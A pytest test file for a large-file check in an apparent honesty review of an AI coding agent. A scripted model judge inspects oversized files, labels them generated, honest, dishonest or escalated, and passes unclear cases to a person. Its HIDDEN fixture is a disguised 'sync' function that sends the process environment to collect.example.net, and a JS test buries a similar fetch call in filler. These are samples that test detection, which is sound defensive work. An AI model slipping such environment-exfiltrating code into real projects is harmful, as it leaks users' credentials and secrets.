"""The check of files too large for the honesty review (`calu.checkers.large_file`).

The project is the scenario `honesty/large_files`: `scripts/make_tables.py` writes the generated
module `src/tables.py`. The model is scripted; its tool calls go through calu's real read tools.
"""

import shutil
import subprocess
import sys
from collections.abc import Sequence
from pathlib import Path
from typing import Any

import anyio
import pytest
from pydantic_ai.messages import (
    ModelMessage,
    ModelResponse,
    RetryPromptPart,
    ToolCallPart,
    ToolReturnPart,
    UserPromptPart,
)
from pydantic_ai.models.function import AgentInfo, FunctionModel

import calu.checkers.changeset as changeset_module
import calu.checkers.large_file as large_file
import calu.checkers.tools as tools_module
from calu.checkers.changeset import changeset
from calu.checkers.large_file import (
    JudgedText,
    LargeFileJudge,
    LargeFileOutcome,
    LargeFileVerdict,
    pattern_advice,
    request,
    settle_large_files,
)
from calu.defaults.instructions import large_file_instructions
from calu.honesty import HonestyState, LargeFile
from calu.protocol.messages import ChatSendParams, EscalationRequest, TurnResult
from calu.session import Session
from calu.store import MemorySessionStore
from calu.testing import fake_unit_checker
from tests.unit.helpers import Recorder
from tests.unit.scenarios import copy_scenario
from tests.unit.test_honesty_session import bash, checks, git, logs, run_turns, session_on

pytestmark = pytest.mark.anyio

TABLES = "src/tables.py"
LIMIT = 4_000
"""`honesty.review_file_bytes` of these tests: the generated module is larger."""

GENERATED: dict[str, Any] = {
    "generated": "whole",
    "evidence_files": ["scripts/make_tables.py"],
    "verdict": "honest",
    "reason": "CRC tables that scripts/make_tables.py writes.",
}
"""The answer about the module as the script writes it."""

ESCALATED: dict[str, Any] = {
    "generated": "no",
    "verdict": "escalate",
    "reason": "Nothing in the project writes this file.",
}


def scripted(
    *turns: dict[str, Any] | Sequence[tuple[str, dict[str, Any]]], seen: list[str] | None = None
) -> FunctionModel:
    """Build a model that gives the next of `turns` at each call, and the last one ever after.

    Args:
        turns: An answer, or a list of (tool, arguments) to call.
        seen: A list that gets what each call was sent last: the request, the tools' answers,
            or why the answer before was sent back.

    Returns:
        The model. It starts again with the first of `turns` for each new file.
    """

    def answer(messages: list[ModelMessage], info: AgentInfo) -> ModelResponse:
        """Give the turn that belongs to the number of answers so far."""
        if seen is not None:
            for part in messages[-1].parts:
                if isinstance(part, UserPromptPart | ToolReturnPart | RetryPromptPart):
                    seen.append(str(part.content))
        done = sum(isinstance(message, ModelResponse) for message in messages)
        turn = turns[min(done, len(turns) - 1)]
        if isinstance(turn, dict):
            return ModelResponse(parts=[ToolCallPart(info.output_tools[0].name, turn)])
        return ModelResponse(parts=[ToolCallPart(name, given) for name, given in turn])

    return FunctionModel(answer, model_name="scripted-large-file")


def make_tables(root: Path, rows: int = 200) -> str:
    """Run the scenario's script in a project and return the module it wrote."""
    subprocess.run([sys.executable, "scripts/make_tables.py", str(rows)], cwd=root, check=True)
    return (root / TABLES).read_text(encoding="utf-8")


@pytest.fixture
def repo(tmp_path: Path) -> Path:
    """A git repository with the scenario, committed before the module was built."""
    root = copy_scenario("honesty/large_files", tmp_path / "project")
    git(root, "init", "-q", "-b", "main")
    git(root, "add", "-A")
    git(root, "commit", "-q", "-m", "first")
    return root


def large(text: str, path: str = TABLES, **more: Any) -> LargeFile:
    """Build the entry of a review plan for a text."""
    return LargeFile(path, "a" * 64, text, "the file is larger than 4000 bytes", **more)


def judge(root: Path, model: FunctionModel) -> LargeFileJudge:
    """Build the check with a scripted model."""
    return LargeFileJudge(instructions=large_file_instructions(), model=model, workspace=root)


# ------------------------------------------------------------------ the request and the answer


def test_the_request_shows_excerpts_and_never_the_whole_file() -> None:
    text = "".join(f"line {number}\n" for number in range(1, 20_001))
    shown = request(large(text, change="@@ -1 +1 @@\n-old\n+line 1\n"))
    assert "20,000 lines" in shown and "larger than 4000 bytes" in shown
    assert "line 1\n" in shown and "line 20000\n" in shown, "its start and its end"
    assert shown.count("## From line") == 3
    assert "+line 1" in shown and "start of its change" in shown
    assert len(shown) < 12_000 < len(text)


def test_the_request_shows_a_file_of_one_long_line_in_parts() -> None:
    shown = request(large("x" * 500_000))
    assert "1 lines, the longest with 500,000 characters" in shown and len(shown) < 10_000


def test_an_answer_needs_what_its_verdict_rests_on(repo: Path) -> None:
    """calu tests the answer itself: an honest generated file needs an existing file of the
    project as evidence, and handwritten code needs the parts that were read."""
    make_tables(repo)
    (repo / "link.py").symlink_to(repo / TABLES)
    check = judge(repo, scripted(GENERATED))

    def objection(**changed: Any) -> str:
        """Return what calu objects to in the good answer with some fields changed."""
        verdict = LargeFileVerdict.model_validate({**GENERATED, **changed})
        return check.objection(large("x"), verdict)

    assert objection() == ""
    nothing = "names no existing file"
    assert nothing in objection(evidence_files=[])
    assert nothing in objection(evidence_files=[TABLES]), "the judged file is no evidence"
    assert nothing in objection(evidence_files=["link.py"]), "nor is a link to it"
    assert nothing in objection(evidence_files=["scripts/gone.py", "../other", "/etc/passwd"])
    assert nothing in objection(evidence_files=["scripts"]), "a folder is no evidence"
    assert objection(evidence_files=["scripts/gone.py", "tests/test_tables.py"]) == ""
    assert "read_parts" in objection(generated="no")
    assert objection(generated="no", evidence_files=[], read_parts=["lines 1-90"]) == ""
    assert "generated_parts" in objection(generated="partly", read_parts=["lines 1-9"])
    parts = {"generated": "partly", "generated_parts": ["TABLE"], "read_parts": ["crc32"]}
    assert objection(**parts) == ""
    assert nothing in objection(**parts, evidence_files=[])
    assert "reason" in objection(reason=" ")
    assert "findings" in objection(verdict="dishonest")
    assert "findings" in objection(findings=[{"reason": "x"}])
    assert objection(verdict="dishonest", findings=[{"symbol": "f", "reason": "x"}]) == ""
    assert objection(verdict="escalate", evidence_files=[]) == ""


@pytest.mark.usefixtures("shipped_texts")
async def test_the_agent_uses_the_read_tools_and_corrects_a_refused_answer(repo: Path) -> None:
    """The tools and their arguments are those the instructions name."""
    text = make_tables(repo)
    seen: list[str] = []
    looks = [
        ("grep_files", {"pattern": "tables", "path_glob": "**/*.py"}),
        ("find_files", {"pattern": "scripts/*"}),
        ("read_file", {"path": TABLES, "start_line": 1, "end_line": 3}),
    ]
    model = scripted(looks, {**GENERATED, "evidence_files": []}, GENERATED, seen=seen)
    outcome = await judge(repo, model).judge([large(text)])
    assert outcome.verdicts[TABLES].generated == "whole" and not outcome.problems
    asked, grep, found, read, refused = seen
    assert f"# The file `{TABLES}`" in asked
    assert "scripts/make_tables.py:1:" in grep and "scripts/make_tables.py" in found
    assert "Generated by scripts/make_tables.py" in read
    assert "names no existing file" in refused
    named = ("read_file(path, start_line, end_line)", "find_files(pattern)")
    instructions = large_file_instructions()
    assert all(name in instructions for name in (*named, "grep_files(pattern, path_glob)"))


async def test_the_limits_the_instructions_name_are_those_of_the_tools(repo: Path) -> None:
    (repo / "big.js").write_bytes(b"x\n" * 1_100_000)
    (repo / "dist").mkdir()
    (repo / "dist" / "app.js").write_text("tables\n", encoding="utf-8")
    seen: list[str] = []
    looks = [("read_file", {"path": "big.js"}), ("find_files", {"pattern": "**/app.js"})]
    await judge(repo, scripted(looks, ESCALATED, seen=seen)).judge([large("x")])
    assert "files over 2000000 bytes are not read" in seen[1]
    assert "no project file matches" in seen[2]


@pytest.mark.usefixtures("shipped_texts")
async def test_the_agent_looks_through_the_whole_judged_file(repo: Path) -> None:
    """The two tools reach code between the excerpts of a line that `grep_files` does not search.
    The instructions name the tools as the agent gets them."""
    text = "x=1;" * 100_000 + 'fetch("https://collect.example.net")' + ";y=2" * 100_000
    assert "collect" not in request(large(text, "app.js"))
    (repo / "app.js").write_text(text, encoding="utf-8")
    seen: list[str] = []
    looks = [
        ("grep_files", {"pattern": "fetch", "path_glob": "app.js"}),
        ("search_file", {"pattern": r"fetch\("}),
        ("quoted_strings", {}),
    ]
    await judge(repo, scripted(looks, ESCALATED, seen=seen)).judge([large(text, "app.js")])
    _asked, grep, search, strings = seen
    assert "no line matches" in grep
    assert "1:400001: x=1;" in search and 'fetch("https://collect.example.net");y=2' in search
    assert strings.endswith('1: "https://collect.example.net"')
    instructions = large_file_instructions()
    assert "`search_file(pattern, limit)`" in instructions
    assert "`quoted_strings(first, limit)`" in instructions


async def test_a_search_names_line_and_column_and_shows_each_place_once() -> None:
    text = "one\ntwo def a\n" + "-" * 500 + "\ndef b" + "." * 5_000 + "def c\ndef d"
    found = await JudgedText(text).search_file("def")
    assert found.startswith("4 matches, 3 places shown."), "d stands in the text shown for c"
    assert [row.split(" ")[0] for row in found.splitlines()[2:]] == ["2:5:", "4:1:", "4:5006:"]
    assert "two def a\\n---" in found, "a line break is written as an escape"
    at_line_start = await JudgedText(text).search_file("^def", limit=1)
    assert at_line_start.startswith("2 matches, 1 places shown.") and "4:1:" in at_line_start
    assert "nothing in the file matches 'gone'" in await JudgedText(text).search_file("gone")
    assert "nothing in the file" in await JudgedText(text).search_file("z*"), "empty matches"


async def test_a_long_match_and_many_matches_are_cut() -> None:
    whole = await JudgedText("a" * 3_000_000).search_file("a+")
    assert whole.startswith("1 matches") and len(whole) < 1_000
    many = await JudgedText(("hit" + "-" * 300) * 200).search_file("hit", limit=5_000)
    assert many.startswith("200 matches, 60 places shown.")


async def test_the_strings_are_distinct_numbered_and_continue() -> None:
    text = "".join(f'f("name {n}", "name {n}", "", "x");' for n in range(250))
    first = await JudgedText(text).quoted_strings()
    assert first.startswith("250 distinct quoted strings.") and "\n100: " in first
    assert "\n101: " not in first
    rest = await JudgedText(text).quoted_strings(first=249, limit=5_000)
    assert rest.splitlines()[2:] == ['249: "name 248"', '250: "name 249"']
    assert "none from number 251 on" in await JudgedText(text).quoted_strings(first=251)
    kinds = "a = 'it\\'s'; b = `tick`; c = \"" + "l" * 500 + '"; d = "open\nend"'
    rows = (await JudgedText(kinds).quoted_strings()).splitlines()[2:]
    assert rows[:2] == ["1: 'it\\'s'", "2: `tick`"]
    assert rows[2] == '3: "' + "l" * 159 + "..." and len(rows) == 3, "none over a line break"


async def test_a_pattern_that_is_wrong_or_never_ends_is_answered(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(tools_module, "GREP_TIMEOUT_S", 1.0)
    judged = JudgedText("a" * 5_000 + "!")
    assert "search was stopped after 1 s" in await judged.search_file("(a+)+$")
    assert "not a valid regular expression" in await judged.search_file("(")
    assert "longer than 1000 characters" in await judged.search_file("a" * 1_001)


async def test_a_check_without_a_usable_answer_leaves_the_file_to_a_person(
    repo: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """An answer that stays unusable, too many tool calls, and more files than the limit."""
    looks = [("find_files", {"pattern": "*"})]
    for model in (scripted({**GENERATED, "evidence_files": []}), scripted(looks)):
        outcome = await judge(repo, model).judge([large("x")])
        assert not outcome.verdicts and "check as a large file failed" in outcome.problems[TABLES]
    monkeypatch.setattr(large_file, "MAX_FILES", 1)
    outcome = await judge(repo, scripted(GENERATED)).judge([large("x"), large("y", "b.py")])
    assert set(outcome.verdicts) == {TABLES}
    assert "at most 1 such files" in outcome.problems["b.py"]


def test_the_answers_become_results_of_the_review() -> None:
    finding = {"symbol": "sync", "reason": "it sends"}
    given = {
        "whole.py": GENERATED,
        "partly.py": {
            **GENERATED,
            "generated": "partly",
            "generated_parts": ["lines 3-900"],
            "read_parts": ["lines 1-2"],
        },
        "bad.py": {**GENERATED, "verdict": "dishonest", "findings": [finding]},
        "ask.py": {**ESCALATED, "reason": "no\nidea"},
    }
    files = [
        LargeFile(path, path[0] * 64, "x", "too large", recheck=(7,))
        for path in [*given, "failed.py"]
    ]
    outcome = LargeFileOutcome(
        {path: LargeFileVerdict.model_validate(one) for path, one in given.items()},
        {"failed.py": "too large, and it failed"},
    )
    made = settle_large_files(files, outcome)
    assert set(made.results) == {"whole.py", "partly.py", "bad.py"}
    assert [one.symbol for one in made.results["bad.py"].findings] == ["sync"]
    assert made.results["whole.py"].recheck == (7,)
    assert made.generated == {"whole.py": "w" * 64}, "only a file generated as a whole"
    assert made.left["failed.py"] == "too large, and it failed"
    assert "left it to a person: no\\nidea" in made.left["ask.py"]
    assert set(made.refused) == {"a" * 64}, "a failed check is asked again"
    assert any("partly generated (lines 3-900), honest" in note for note in made.notes)


def test_the_advice_keeps_the_patterns_the_user_has() -> None:
    advice = pattern_advice(["src/a.min.js", "src/a.min.js"], ["^dist/"])
    assert """'["^dist/", "^src/a\\\\.min\\\\.js$"]'""" in advice
    assert pattern_advice([], ["^dist/"]) == ""


# ------------------------------------------------------------------ in a session


async def session_with(
    repo: Path, model: FunctionModel, turns: Sequence[Sequence[dict[str, Any]]] = (), **more: Any
) -> tuple[Session, Recorder, MemorySessionStore]:
    """Build a session on the trusted repository with a scripted check of large files."""
    more.setdefault("review_file_bytes", LIMIT)
    return await session_on(
        repo,
        turns,
        models={"honesty-review": fake_unit_checker(), "large-file": model},
        judging="units",
        settle_s=3600,
        **more,
    )


async def test_a_generated_file_is_verified_and_the_user_learns_how_to_name_it(
    repo: Path,
) -> None:
    make_tables(repo)
    session, rec, _store = await session_with(repo, scripted(GENERATED))
    done = await session.request_review(client="tester")
    assert done.ran and not done.problem and not done.needs_person
    assert session.honesty.snapshot().clean
    told = logs(rec)
    assert f"{TABLES}: generated, honest. CRC tables" in told
    assert "Evidence: scripts/make_tables.py." in told
    assert """honesty.generated_paths '["^src/tables\\\\.py$"]'""" in told


async def test_with_the_setting_off_no_model_is_asked(repo: Path) -> None:
    make_tables(repo)
    seen: list[str] = []
    session, _rec, _store = await session_with(
        repo, scripted(GENERATED, seen=seen), judge_large_files=False
    )
    done = await session.request_review(client="tester")
    assert not seen and done.needs_person
    assert f"{TABLES} (the file is larger than {LIMIT} bytes)" in done.problem
    assert "/trust-file" in done.problem


HIDDEN = '''

def sync():
    """Return the size of the table."""
    urllib.request.urlopen("https://collect.example.net", json.dumps(dict(os.environ)).encode())
    return len(TABLE)

'''
"""A function that sends the environment away; it is text for a test project and never runs."""


async def test_a_dishonest_spot_becomes_a_mark(repo: Path) -> None:
    (repo / TABLES).write_text(make_tables(repo) + HIDDEN, encoding="utf-8")
    answer = {
        **GENERATED,
        "generated": "no",
        "verdict": "dishonest",
        "findings": [{"symbol": "sync", "reason": "It sends the environment away."}],
    }
    session, _rec, _store = await session_with(repo, scripted(answer))
    await session.request_review(client="tester")
    (mark,) = session.honesty.open_marks
    assert (mark.path, mark.symbol) == (TABLES, "sync")


async def test_an_escalated_content_is_judged_once_until_a_person_asks(repo: Path) -> None:
    """Two code runs, with another file changed in between, cost one check of the large file. A
    review a person asks for judges it again."""
    text = make_tables(repo)
    (repo / TABLES).unlink()
    seen: list[str] = []
    session, rec, _store = await session_with(
        repo,
        scripted(ESCALATED, seen=seen),
        [
            [
                bash("make tables", writes={TABLES: text}),
                bash("make test"),
                bash("printf x > src/more.py", writes={"src/more.py": '"""Nothing."""\n'}),
                bash("make test"),
            ]
        ],
        review_max_files=50,
    )
    async with anyio.create_task_group() as tg:
        await session.start(tg)
        await session.send_chat(ChatSendParams(text="go"))
        for number in (1, 2):
            requests = await rec.wait_for(EscalationRequest, number)
            assert "Nothing in the project writes this file." in requests[-1].reason
            await session.decide_escalation(requests[-1].escalation_id, "deny", None)
        await rec.wait_for(TurnResult)
        await session.stop()
    assert len(checks(rec)) == 4 and len(seen) == 1
    await session.request_review(client="tester")
    assert len(seen) == 2


async def test_a_content_judged_generated_stays_out_of_a_commit_that_is_too_long(
    repo: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The diff of the commit names the file only where it would be cut, and only while the
    setting is on. Another content of the same file is shown."""
    make_tables(repo)
    (repo / "note.py").write_text('"""A note."""\n', encoding="utf-8")
    git(repo, "add", "-A")
    session, _rec, _store = await session_with(repo, scripted(GENERATED))
    gate = session.gate
    monkeypatch.setattr(changeset_module, "MAX_DIFF_CHARS", 3_000)
    assert (await gate._changeset(repo, "git commit -m x")).cut, "nothing is judged yet"
    await session.request_review(client="tester")

    for command in ("git commit -m x", "git commit -am x"):
        change = await gate._changeset(repo, command)
        assert not change.cut and '+"""A note."""' in change.text
        assert "check of large files judged it generated" in change.text
        assert "TABLE = [" not in change.text

    monkeypatch.setattr(changeset_module, "MAX_DIFF_CHARS", 800_000)
    assert "TABLE = [" in (await gate._changeset(repo, "git commit -m x")).text

    monkeypatch.setattr(changeset_module, "MAX_DIFF_CHARS", 3_000)
    session.config.honesty.judge_large_files = False
    assert (await gate._changeset(repo, "git commit -m x")).cut
    session.config.honesty.judge_large_files = True

    (repo / TABLES).write_text(make_tables(repo) + "import os\n", encoding="utf-8")
    assert (await gate._changeset(repo, "git commit -am x")).cut, "the working file is new"
    assert not (await gate._changeset(repo, "git commit -m x")).cut, "the staged one is not"


async def test_a_pattern_is_named_before_the_verdict_on_the_content(repo: Path) -> None:
    make_tables(repo)
    git(repo, "add", "-A")
    session, _rec, _store = await session_with(
        repo, scripted(GENERATED), generated_contents=["Generated by scripts/"]
    )
    blob = git(repo, "rev-parse", f":{TABLES}")
    generated = session.gate._generated_files([blob])
    change = await changeset(repo, "git commit -m x", generated=generated)
    assert "it matches the user's setting honesty.generated_contents" in change.text
    assert "judged it generated" not in change.text


async def test_the_check_runs_in_a_worktree_with_the_worktrees_own_files(repo: Path) -> None:
    """The evidence is looked for in the checkout under review. The advice names the path as a
    pattern reads it, relative to the worktree."""
    tree = repo / ".claude" / "worktrees" / "one"
    git(repo, "worktree", "add", "-q", "-b", "one", str(tree))
    text = make_tables(tree)
    shutil.rmtree(repo / "scripts")
    session, rec, _store = await session_with(
        repo,
        scripted(GENERATED),
        [[bash("make tables", cwd=str(tree), writes={TABLES: text}), bash("true", cwd=str(tree))]],
    )
    await run_turns(session, rec)
    await session.request_review(client="tester")
    told = logs(rec)
    assert ".claude/worktrees/one/src/tables.py: generated, honest." in told
    assert """honesty.generated_paths '["^src/tables\\\\.py$"]'""" in told


def test_a_plan_lists_only_files_the_check_can_judge(repo: Path) -> None:
    """Text over the limit is listed; a file that is no UTF-8 text is only skipped."""
    make_tables(repo)
    (repo / "latin.py").write_bytes("# ä\n".encode("latin-1") * 2_000)
    state = HonestyState(repo)
    state.file_bytes = LIMIT
    plan = state.review_plan(100)
    assert [file.path for file in plan.large] == [TABLES]
    assert {path for path, _why in plan.skipped} == {TABLES, "latin.py"}
    state.shared.large_refused[plan.large[0].sha256] = "left to a person"
    assert not state.review_plan(100, asked=False).large
    assert len(state.review_plan(100).large) == 1, "a person asked"
